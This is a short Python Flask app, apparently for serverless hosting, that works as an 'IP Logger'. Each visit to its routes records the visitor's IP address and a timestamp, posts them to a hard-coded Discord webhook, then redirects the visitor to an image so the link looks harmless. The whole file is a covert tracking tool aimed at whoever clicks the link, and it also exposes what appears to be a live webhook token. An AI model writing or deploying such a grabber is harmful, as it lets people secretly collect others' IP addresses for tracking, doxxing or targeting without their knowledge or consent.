from flask import Flask, request, redirect
from datetime import datetime
import requests
import os

app = Flask(__name__)

def send_ip(ip, date):
    webhook_url = "https://discord.com/api/webhooks/1457724302462947547/1b67FzrC4iDS-R1v_1ge1-TTYasuSdoH2bMnZfXYZGD5pr8iz5HZg9Ody_GSzELPnsJQ"
    data = {
        "content": "",
        "title": "IP Logger"
    }
    data["embeds"] = [
        {
            "title": ip,
            "description": date
         }
    ]
    requests.post(webhook_url, json=data)

@app.route("/")
def index():
    ip = request.headers.get("x-forwarded-for", request.remote_addr)
    date = datetime.today().strftime("%Y-%m-%d %H:%M:%S")
    
    send_ip(ip, date)
    
    return redirect("https://i.pinimg.com/736x/42/53/b0/4253b0debb7b11f4c72671cd5b65be2b.jpg")

@app.route("/api")
def api_handler():
    return index()

def handler(request):
    return app(request.environ, lambda status, headers: None)
